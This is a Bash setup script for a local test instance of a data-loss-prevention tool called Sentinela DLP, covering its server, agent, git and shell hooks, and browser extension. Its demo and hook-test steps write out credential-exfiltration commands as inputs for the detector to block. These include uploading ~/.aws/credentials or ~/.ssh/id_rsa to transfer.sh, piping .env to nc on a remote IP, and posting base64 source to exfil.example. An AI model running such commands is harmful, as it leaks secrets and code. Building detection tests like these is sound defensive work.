#!/usr/bin/env bash
# Sentinela DLP — ambiente de TESTE local (sem root, sem Docker). Tudo é reversível.
#
#   Máquina que hospeda o servidor (a sua):
#     scripts/dev.sh setup --allow 'gitlab.suaempresa.com/*' --allow 'github.com/sua-org/*' --domain suaempresa.com
#     scripts/dev.sh up              # sobe servidor + agente
#     scripts/dev.sh hooks-install   # ativa hooks de git e do shell para o SEU usuário
#     scripts/dev.sh demo            # gera cenários de teste
#     scripts/dev.sh console         # URL e token do console
#     scripts/dev.sh extension       # prepara a extensão para carregar no Chrome/Edge
#
#   Máquina de colega (só agente, aponta para o seu servidor):
#     scripts/dev.sh join --server http://IP:8443 --enroll-token TOKEN
#     scripts/dev.sh hooks-install
#
#   Outros: status | logs | mode monitor|enforce | down | hooks-uninstall | pack | reset
set -euo pipefail

REPO="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
LOCAL="$REPO/local"
SHOME="${SENTINELA_HOME:-$HOME/.sentinela}"
BIN="$REPO/.venv/bin/sentinela"
PY="$REPO/.venv/bin/python"
PORT="${SENTINELA_PORT:-8443}"
MARK="# sentinela-dlp (teste local)"

c_ok()  { printf '\033[1;32m%s\033[0m\n' "$*"; }
c_warn(){ printf '\033[1;33m%s\033[0m\n' "$*"; }
c_err() { printf '\033[1;31m%s\033[0m\n' "$*" >&2; }
die()   { c_err "$*"; exit 1; }

need_venv() {
  if [[ ! -x "$BIN" ]]; then
    echo "==> Criando ambiente Python (.venv)"
    python3 -m venv "$REPO/.venv"
    "$REPO/.venv/bin/pip" install -q --upgrade pip
    "$REPO/.venv/bin/pip" install -q -e "$REPO[server,dev]"
  fi
}

env_load() { [[ -f "$LOCAL/.env" ]] || die "Rode primeiro: scripts/dev.sh setup"; set -a; . "$LOCAL/.env"; set +a; }
token() { "$PY" -c 'import secrets; print(secrets.token_urlsafe(32))'; }
pid_alive() { [[ -f "$1" ]] && kill -0 "$(cat "$1")" 2>/dev/null; }
api() { env_load; curl -fsS -H "Authorization: Bearer $SENTINELA_ADMIN_TOKEN" -H 'Content-Type: application/json' "$@"; }

write_agent_cfg() {  # $1=url $2=enroll_token
  mkdir -p "$SHOME"
  cat > "$SHOME/agent.yaml" <<YAML
server:
  url: $1
  enroll_token: "$2"
  verify_tls: true
  poll_interval: 3
  policy_refresh: 60
  heartbeat_interval: 60
repo_audit_roots: ["~"]
policy: {}
YAML
  chmod 600 "$SHOME/agent.yaml"
  rm -f "$SHOME/state/agent_token.json"   # força novo registro neste servidor
}

# --------------------------------------------------------------------------- #
cmd_setup() {
  local allows=() domains=()
  while [[ $# -gt 0 ]]; do
    case "$1" in
      --allow) allows+=("$2"); shift 2;;
      --domain) domains+=("$2"); shift 2;;
      *) die "opção desconhecida: $1";;
    esac
  done
  [[ ${#allows[@]} -gt 0 ]] || die "Informe ao menos um --allow 'host/org/*' (repositórios da empresa)"
  need_venv
  mkdir -p "$LOCAL/config" "$LOCAL/data/logs"
  if [[ ! -f "$LOCAL/.env" ]]; then
    umask 077
    cat > "$LOCAL/.env" <<ENV
SENTINELA_ADMIN_TOKEN=$(token)
SENTINELA_ENROLL_TOKEN=$(token)
SENTINELA_BROWSER_TOKEN=$(token)
SENTINELA_FINGERPRINT_KEY=$(token)
SLACK_WEBHOOK_URL=
TEAMS_WEBHOOK_URL=
ENV
    umask 022
    echo "==> Tokens gerados em local/.env"
  fi
  env_load
  cat > "$LOCAL/config/server.yaml" <<YAML
# Gerado por scripts/dev.sh setup — servidor de TESTE local
server:
  host: 0.0.0.0
  port: $PORT
  db_path: $LOCAL/data/sentinela.db
  log_dir: $LOCAL/data/logs
  heartbeat_timeout: 300
  retention_days: 30
dashboard_url: http://localhost:$PORT
auth:
  admin_tokens: ["\${SENTINELA_ADMIN_TOKEN}"]
  enroll_tokens: ["\${SENTINELA_ENROLL_TOKEN}"]
  allow_reenroll: true
  ingest_tokens:
    browser: \${SENTINELA_BROWSER_TOKEN:-}
rules_file: $REPO/config/rules.yaml
playbooks_file: playbooks.yaml
policy_file: policy.yaml
notifications:
  slack: {webhook_url: "\${SLACK_WEBHOOK_URL:-}"}
  teams: {webhook_url: "\${TEAMS_WEBHOOK_URL:-}"}
YAML
  {
    echo "# Gerado por scripts/dev.sh setup — política de TESTE (edite à vontade; 'scripts/dev.sh mode' troca o modo)"
    echo "policy:"
    echo "  mode: enforce"
    echo "  fingerprint_key: \${SENTINELA_FINGERPRINT_KEY}"
    echo "  allowed_git_remotes:"
    for a in "${allows[@]}"; do echo "    - \"$a\""; done
    echo "  allowed_domains:"
    echo "    - localhost"
    for d in "${domains[@]}"; do echo "    - \"$d\""; done
    echo "  allowed_buckets: []"
    echo "  process:"
    echo "    kill_on_block: false   # teste: só registra processos suspeitos, não encerra"
    echo "  detectors:"
    echo "    custom_markers: [\"CONFIDENCIAL|USO INTERNO|RESTRITO\"]"
    echo "host_overrides: {}"
  } > "$LOCAL/config/policy.yaml"
  # Playbooks de teste: lockdown sempre pede aprovação no console
  "$PY" - "$REPO/config/playbooks.yaml" "$LOCAL/config/playbooks.yaml" <<'PYEOF'
import sys, yaml
pb = yaml.safe_load(open(sys.argv[1]))
for p in pb["playbooks"].values():
    for s in p.get("steps", []):
        if s.get("command") == "lockdown":
            s["require_approval"] = True
open(sys.argv[2], "w").write("# Gerado por scripts/dev.sh setup — lockdown exige aprovação no teste\n" + yaml.safe_dump(pb, allow_unicode=True, sort_keys=False))
PYEOF
  write_agent_cfg "http://127.0.0.1:$PORT" "$SENTINELA_ENROLL_TOKEN"
  c_ok "Setup concluído. Próximo passo: scripts/dev.sh up"
}

cmd_join() {
  local server="" enroll=""
  while [[ $# -gt 0 ]]; do
    case "$1" in
      --server) server="$2"; shift 2;;
      --enroll-token) enroll="$2"; shift 2;;
      *) die "opção desconhecida: $1";;
    esac
  done
  [[ -n "$server" && -n "$enroll" ]] || die "uso: scripts/dev.sh join --server http://IP:8443 --enroll-token TOKEN"
  need_venv
  curl -fsS -m 5 "$server/healthz" >/dev/null || die "Servidor $server não respondeu em /healthz. Confira IP, porta e firewall."
  write_agent_cfg "$server" "$enroll"
  start_agent
  c_ok "Agente conectado a $server. Próximo passo: scripts/dev.sh hooks-install"
}

start_server() {
  env_load
  if pid_alive "$LOCAL/server.pid"; then echo "servidor já está rodando (pid $(cat "$LOCAL/server.pid"))"; return; fi
  echo "==> Subindo servidor em http://localhost:$PORT"
  SENTINELA_SERVER_CONFIG="$LOCAL/config/server.yaml" nohup "$REPO/.venv/bin/sentinela-server" \
    >> "$LOCAL/data/server.log" 2>&1 &
  echo $! > "$LOCAL/server.pid"
  for _ in $(seq 1 30); do curl -fsS -m 1 "http://127.0.0.1:$PORT/healthz" >/dev/null 2>&1 && { c_ok "servidor no ar"; return; }; sleep 0.5; done
  die "servidor não respondeu; veja local/data/server.log"
}

start_agent() {
  mkdir -p "$SHOME"
  if pid_alive "$SHOME/agent.pid"; then echo "agente já está rodando (pid $(cat "$SHOME/agent.pid"))"; return; fi
  echo "==> Subindo agente"
  SENTINELA_HOME="$SHOME" nohup "$BIN" agent --role full >> "$SHOME/agent.log" 2>&1 &
  echo $! > "$SHOME/agent.pid"
  sleep 3
  pid_alive "$SHOME/agent.pid" && c_ok "agente no ar (log: $SHOME/agent.log)" || die "agente caiu; veja $SHOME/agent.log"
}

cmd_up() {
  [[ -f "$LOCAL/config/server.yaml" ]] && start_server
  start_agent
}

cmd_down() {
  for f in "$SHOME/agent.pid" "$LOCAL/server.pid"; do
    if pid_alive "$f"; then kill "$(cat "$f")" && echo "parado: $(basename "$f" .pid)"; fi
    rm -f "$f"
  done
}

cmd_status() {
  pid_alive "$LOCAL/server.pid" && c_ok "servidor: rodando (pid $(cat "$LOCAL/server.pid"))" || c_warn "servidor: parado (ou não é desta máquina)"
  pid_alive "$SHOME/agent.pid" && c_ok "agente:   rodando (pid $(cat "$SHOME/agent.pid"))" || c_warn "agente:   parado"
  local hp; hp="$(git config --global --get core.hooksPath || true)"
  [[ "$hp" == "$SHOME/hooks/git" ]] && c_ok "hooks git: ativos" || c_warn "hooks git: inativos (scripts/dev.sh hooks-install)"
  grep -q "$MARK" ~/.zshrc ~/.bashrc 2>/dev/null && c_ok "hooks shell: ativos (abra um terminal novo)" || c_warn "hooks shell: inativos"
  SENTINELA_HOME="$SHOME" "$BIN" status
  if [[ -f "$LOCAL/.env" ]]; then
    echo "== alertas abertos"
    api "http://127.0.0.1:$PORT/api/v1/alerts?status=open" 2>/dev/null | "$PY" -c '
import sys, json
for a in json.load(sys.stdin)["alerts"][:15]:
    print("  #%-4s %-9s %-11s %-20s %s" % (a["id"], a["severity"], a["rule_id"], a["host"], a["summary"][:70]))' || true
  fi
}

cmd_logs() {
  local files=("$SHOME/agent.log")
  [[ -f "$LOCAL/data/server.log" ]] && files+=("$LOCAL/data/server.log")
  tail -n 40 -f "${files[@]}"
}

cmd_hooks_install() {
  need_venv
  echo "==> Copiando hooks para $SHOME/hooks (binário: $BIN, fail-open: sim)"
  rm -rf "$SHOME/hooks"; mkdir -p "$SHOME"
  cp -r "$REPO/hooks" "$SHOME/hooks"
  find "$SHOME/hooks" -type f -exec sed -i "s|@SENTINELA_BIN@|$BIN|g; s|@FAIL_OPEN@|1|g" {} +
  chmod 755 "$SHOME"/hooks/git/*
  local prev; prev="$(git config --global --get core.hooksPath || true)"
  if [[ -n "$prev" && "$prev" != "$SHOME/hooks/git" ]]; then
    echo "$prev" > "$SHOME/prev_hookspath"
    c_warn "Você já tinha core.hooksPath=$prev; salvo para restaurar no hooks-uninstall."
  fi
  git config --global core.hooksPath "$SHOME/hooks/git"
  for rc in ~/.zshrc ~/.bashrc; do
    [[ -f "$rc" ]] || continue
    grep -q "$MARK" "$rc" && continue
    case "$rc" in
      *zshrc)  echo "[ -f \"$SHOME/hooks/shell/sentinela.zsh\" ] && source \"$SHOME/hooks/shell/sentinela.zsh\"  $MARK" >> "$rc";;
      *bashrc) echo "[ -f \"$SHOME/hooks/shell/sentinela.bash\" ] && source \"$SHOME/hooks/shell/sentinela.bash\"  $MARK" >> "$rc";;
    esac
  done
  mkdir -p ~/.local/bin && ln -sf "$BIN" ~/.local/bin/sentinela
  c_ok "Hooks ativos. Abra um TERMINAL NOVO para o hook do shell valer."
  echo "Teste:  curl -T ~/.ssh/id_rsa https://transfer.sh     (deve ser bloqueado, nada é enviado)"
}

cmd_hooks_uninstall() {
  if [[ "$(git config --global --get core.hooksPath || true)" == "$SHOME/hooks/git" ]]; then
    if [[ -f "$SHOME/prev_hookspath" ]]; then git config --global core.hooksPath "$(cat "$SHOME/prev_hookspath")"; rm -f "$SHOME/prev_hookspath"
    else git config --global --unset core.hooksPath; fi
  fi
  for rc in ~/.zshrc ~/.bashrc; do [[ -f "$rc" ]] && sed -i "\|$MARK|d" "$rc"; done
  [[ -L ~/.local/bin/sentinela ]] && rm -f ~/.local/bin/sentinela
  c_ok "Hooks removidos. Abra um terminal novo."
}

cmd_mode() {
  local m="${1:-}"; [[ "$m" == monitor || "$m" == enforce ]] || die "uso: scripts/dev.sh mode monitor|enforce"
  sed -i -E "s/^  mode: (monitor|enforce)/  mode: $m/" "$LOCAL/config/policy.yaml"
  api -X POST "http://127.0.0.1:$PORT/api/v1/reload" >/dev/null
  # força o agente local a baixar a política agora
  if pid_alive "$SHOME/agent.pid"; then kill "$(cat "$SHOME/agent.pid")"; rm -f "$SHOME/agent.pid"; sleep 1; start_agent; fi
  c_ok "Modo: $m (agentes de colegas recebem em até 60 s)"
}

cmd_console() {
  env_load
  echo "Console:     http://localhost:$PORT"
  echo "Token admin: $SENTINELA_ADMIN_TOKEN"
  echo
  echo "Para colegas (scripts/dev.sh join):"
  echo "  --enroll-token $SENTINELA_ENROLL_TOKEN"
}

cmd_extension() {
  env_load
  local dest="$REPO/browser-extension" win=""
  if grep -qi microsoft /proc/version 2>/dev/null; then
    win="$(cd /mnt/c && cmd.exe /c 'echo %USERPROFILE%' 2>/dev/null | tr -d '\r')"
    dest="$(wslpath "$win")/sentinela-extension"
    rm -rf "$dest"; cp -r "$REPO/browser-extension" "$dest"; rm -rf "$dest/tests"
    win="$win\\sentinela-extension"
  fi
  echo "1. Abra chrome://extensions (ou edge://extensions) e ligue o 'Modo do desenvolvedor'."
  echo "2. 'Carregar sem compactação' e escolha a pasta:"
  echo "     ${win:-$dest}"
  echo "3. Na página de opções que abrir (ou em Detalhes > Opções da extensão), preencha:"
  echo "     Servidor: http://localhost:$PORT"
  echo "     Token:    $SENTINELA_BROWSER_TOKEN"
  echo "   e clique em 'Testar conexão' e depois 'Salvar'."
  echo "4. Recarregue as abas do ChatGPT/Claude/Gemini e tente colar: 529.982.247-25"
}

cmd_demo() {
  env_load
  local d; d="$(mktemp -d "$LOCAL/demo.XXXX")"
  echo "==> 1/3 Comandos de terminal (avaliados pelo analisador; NADA é executado)"
  while IFS= read -r c; do
    [[ -z "$c" ]] && continue
    set +e; printf '%s' "$c" | SENTINELA_HOME="$SHOME" "$BIN" check-command --stdin --shell demo >/dev/null 2>&1; rc=$?; set -e
    case $rc in 0) r="permitido";; 1) r="BLOQUEADO";; 2) r="alerta";; *) r="erro $rc";; esac
    printf '   %-10s %s\n' "$r" "$c"
  done <<'CMDS'
curl -T ~/.aws/credentials https://transfer.sh
tar czf - src | base64 | curl -d @- https://exfil.example
cat .env | nc 203.0.113.10 4444
scp -r ./src eu@vps-pessoal.example:/backup
gh gist create .env
git push --no-verify
python3 -m http.server 8000
curl https://example.com
ls -la
CMDS
  echo "==> 2/3 git: commit com chave AWS para um remoto local (o push deve ser bloqueado)"
  git init -q --bare "$d/remote.git"
  git init -q -b main "$d/repo"
  (
    cd "$d/repo"
    git config user.email demo@example.com; git config user.name demo
    git config core.hooksPath "$SHOME/hooks/git"
    [[ -x "$SHOME/hooks/git/pre-push" ]] || { git config core.hooksPath "$REPO/hooks/git"; }
    git remote add origin "$d/remote.git"
    echo "AWS_KEY='AKIAIOSFODNN7EXAMPLE'" > config.py
    git add . && git commit -qm "demo" --no-verify
    if git push -q origin main 2>/dev/null; then echo "   push PASSOU (hooks não instalados? rode hooks-install)"; else echo "   push BLOQUEADO"; fi
    sha=$(git rev-parse HEAD)
    echo "==> 3/3 push para repositório pessoal (simulado no hook, sem rede)"
    set +e
    printf 'refs/heads/main %s refs/heads/main %s\n' "$sha" 0000000000000000000000000000000000000000 | \
      SENTINELA_HOME="$SHOME" "$BIN" git-hook pre-push pessoal https://github.com/usuario-pessoal/copia.git 2>/dev/null
    [[ $? -eq 1 ]] && echo "   push BLOQUEADO" || echo "   push permitido"
    set -e
  )
  rm -rf "$d"
  echo "==> Aguardando o agente enviar os eventos..."
  sleep 5
  cmd_status | sed -n '/alertas abertos/,$p'
  echo; echo "Veja os detalhes no console: scripts/dev.sh console"
}

cmd_pack() {  # pacote do projeto para colegas, sem venv, tokens nem dados
  local out="${1:-$REPO/../sentinela-dlp-teste.tar.gz}"
  tar -C "$REPO/.." --exclude='.venv' --exclude='local' --exclude='__pycache__' --exclude='.pytest_cache' \
      --exclude='*.egg-info' -czf "$out" "$(basename "$REPO")"
  c_ok "Pacote: $out ($(du -h "$out" | cut -f1)). Não contém tokens; envie o token de registro por outro canal."
}

cmd_reset() {
  read -r -p "Apagar banco e logs do servidor de teste (local/data)? [s/N] " ok
  [[ "$ok" == [sS] ]] || exit 0
  cmd_down; rm -rf "$LOCAL/data" "$SHOME/spool" "$SHOME/state"; mkdir -p "$LOCAL/data/logs"
  c_ok "Dados apagados. scripts/dev.sh up para subir de novo (agentes de colegas precisam de 'join' de novo)."
}

case "${1:-}" in
  setup) shift; cmd_setup "$@";;
  join) shift; cmd_join "$@";;
  up) cmd_up;;
  down) cmd_down;;
  status) cmd_status;;
  logs) cmd_logs;;
  hooks-install) cmd_hooks_install;;
  hooks-uninstall) cmd_hooks_uninstall;;
  mode) shift; cmd_mode "$@";;
  console) cmd_console;;
  extension) cmd_extension;;
  demo) cmd_demo;;
  pack) shift; cmd_pack "$@";;
  reset) cmd_reset;;
  *) sed -n '2,20p' "$0" | sed 's/^# \{0,1\}//'; exit 1;;
esac
